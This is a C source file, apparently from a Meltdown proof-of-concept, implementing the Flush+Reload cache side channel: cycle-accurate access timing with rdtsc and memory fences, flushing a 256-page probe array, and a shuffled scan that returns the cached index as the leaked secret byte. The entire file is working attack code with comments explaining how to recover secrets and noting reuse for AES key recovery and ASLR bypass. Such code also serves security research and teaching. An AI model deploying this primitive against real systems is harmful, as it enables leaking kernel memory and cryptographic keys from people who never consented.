/*
 * flush_reload.c — Flush+Reload Cache Side Channel Implementation
 *
 * CK: three things happen here:
 *
 *   1. time_access(): measure how long a single memory access takes.
 *      fast = cache hit, slow = DRAM = was flushed and not reloaded.
 *
 *   2. flush_probe_array(): evict all 256 pages of the probe array from
 *      cache before each attack attempt. clean state = no false positives.
 *
 *   3. scan_probe_array(): after the transient instruction sequence runs,
 *      exactly one probe array page should be in cache (the one corresponding
 *      to the secret byte). we find it by timing all 256 pages.
 *
 * this file has no knowledge of Meltdown specifically — it's a general
 * Flush+Reload implementation. the same primitive is used in many other
 * side-channel attacks (AES key recovery, ASLR bypass, etc.)
 */

#include "flush_reload.h"

#include <stdint.h>
#include <stdlib.h>

/*
 * time how long it takes to load one byte from addr
 *
 * CK: the sandwich looks like:
 *   mfence — serialize everything before the measurement
 *   rdtsc  — capture start cycle count
 *   load   — the thing we're timing
 *   mfence — serialize the load before we read the clock
 *   rdtsc  — capture end cycle count
 *
 * without the fences, out-of-order execution can move rdtsc before the
 * load or after it, completely ruining our timing. the mfences prevent that.
 *
 * the 'volatile' on addr prevents the compiler from caching or optimizing
 * away the load. the (void)dummy prevents dead-code elimination of the load.
 */
uint64_t time_access(volatile uint8_t *addr)
{
    uint64_t start, end;
    volatile uint8_t dummy;

    mem_fence();
    start = read_tsc();
    dummy = *addr;      /* the actual timed memory access */
    mem_fence();
    end = read_tsc();

    (void)dummy;        /* tell compiler this result "matters" */
    return end - start;
}

/*
 * evict all 256 probe array pages from all cache levels
 *
 * CK: must be called before every single attack attempt. if we leave
 * stale data in the cache from a previous attempt, we'll get a false
 * hit during the scan even though the current attempt didn't do anything.
 *
 * the mfence at the end ensures all clflush instructions have completed
 * before we proceed to the attack. without it, some flushes might still
 * be "in-flight" when the transient instruction sequence starts, potentially
 * leaving some probe pages still cached.
 */
void flush_probe_array(volatile uint8_t *probe_array)
{
    int i;
    for (i = 0; i < PROBE_ENTRIES; i++) {
        cache_flush(&probe_array[i * PROBE_PAGE_SIZE]);
    }
    mem_fence();
}

/*
 * scan the probe array to find which page got loaded into cache
 *
 * CK: Fisher-Yates shuffle for the scan order. the shuffle only needs to
 * break the sequential pattern — it doesn't need to be cryptographically
 * strong. rand() is fine here.
 *
 * we look for the FIRST entry below CACHE_HIT_THRESHOLD. why first and not
 * minimum? because in practice, the genuine hit is very clearly below the
 * threshold while everything else is clearly above. looking for minimum
 * would require scanning all 256 entries every time, which adds latency.
 * stopping at the first hit is faster and just as accurate in practice.
 *
 * returns -1 if no cache hit detected at all. this happens when:
 *   - the race condition was lost (exception fired before transient sequence)
 *   - the zero-bias case (secret was 0x00) — handled separately in meltdown.c
 *   - we're on a KPTI-patched system (kernel address not mapped at all)
 */
int scan_probe_array(volatile uint8_t *probe_array)
{
    /* build index array for shuffled scan */
    int order[PROBE_ENTRIES];
    int i;

    for (i = 0; i < PROBE_ENTRIES; i++) {
        order[i] = i;
    }

    /* Fisher-Yates shuffle */
    for (i = PROBE_ENTRIES - 1; i > 0; i--) {
        int j = rand() % (i + 1);
        int tmp  = order[i];
        order[i] = order[j];
        order[j] = tmp;
    }

    /* scan in shuffled order, return first cache hit */
    for (i = 0; i < PROBE_ENTRIES; i++) {
        int idx = order[i];
        volatile uint8_t *target = &probe_array[idx * PROBE_PAGE_SIZE];

        uint64_t t = time_access(target);

        if (t < CACHE_HIT_THRESHOLD) {
            return idx;     /* this index = the secret byte value */
        }
    }

    return -1;  /* no hit — attack attempt failed or race was lost */
}
